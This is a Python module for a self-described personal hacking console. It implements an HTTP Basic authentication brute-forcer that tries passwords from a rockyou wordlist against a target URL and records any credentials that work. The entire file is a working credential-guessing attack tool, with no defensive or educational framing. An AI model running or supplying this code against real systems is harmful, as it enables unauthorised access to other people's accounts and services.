# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/cred_http_basic_brute.py — NEW FILE. HTTP Basic auth brute.
import base64
import threading
import queue as _q
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "cred_http_basic_brute",
    "category": "creds",
    "description": "HTTP Basic auth brute — Authorization header",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "USER": "admin",
    "WORDLIST": "/data/data/com.termux/files/home/rockyou.txt",
    "DELAY": "0.2",
    "MAX_ATTEMPTS": "1000",
}
REQUIRED = ["TARGET", "WORDLIST"]

_lock = threading.Lock()
_state = {"found": False, "attempts": 0, "stop": False}


def _try_one(client, url, user, password, findings):
    if _state["stop"]:
        return False
    creds = base64.b64encode(f"{user}:{password}".encode()).decode()
    r = client.get(url, headers={"Authorization": f"Basic {creds}"})
    if r.ok and r.status in (200, 201, 202, 204, 301, 302):
        with _lock:
            found(f"Username - {user} and Password - {password} found.")
            _state["found"] = True
            if findings:
                findings.add_cred(user, password, url, service="http_basic")
            _state["stop"] = True
        return True
    return False


def run(options, findings=None):
    target = options["TARGET"].strip()
    user = options["USER"]
    wl = options["WORDLIST"]
    delay = float(options.get("DELAY", "0.2"))
    max_attempts = int(options.get("MAX_ATTEMPTS", "1000"))

    client = get_client(findings.workspace if findings else "default")
    module("HTTP BASIC AUTH BRUTE")
    info(f"Target: {target}")
    info(f"User: {user}")

    # baseline — confirm the target actually requires auth
    r0 = client.get(target)
    if r0.ok and r0.status not in (401, 403):
        info(f"baseline HTTP {r0.status} — target may not require Basic auth")
        if r0.status == 200:
            warn("target returned 200 without auth — check if this is even a login endpoint")

    try:
        with open(wl, "r", encoding="latin-1") as f:
            pwds = [l.strip() for l in f if l.strip()][:max_attempts]
    except Exception as e:
        err(f"wordlist error: {e}")
        return
    info(f"loaded {len(pwds)} passwords")

    _state.update({"found": False, "attempts": 0, "stop": False})
    start = time.time()
    for pw in pwds:
        _state["attempts"] += 1
        if _try_one(client, target, user, pw, findings):
            break
        if _state["attempts"] % 50 == 0:
            info(f"  {_state['attempts']} attempts...")
        time.sleep(delay)

    elapsed = time.time() - start
    divider()
    if _state["found"]:
        success(f"HTTP Basic auth cracked in {_state['attempts']} attempts ({elapsed:.1f}s)")
    else:
        info(f"HTTP Basic auth — {_state['attempts']} attempts, no match ({elapsed:.1f}s)")
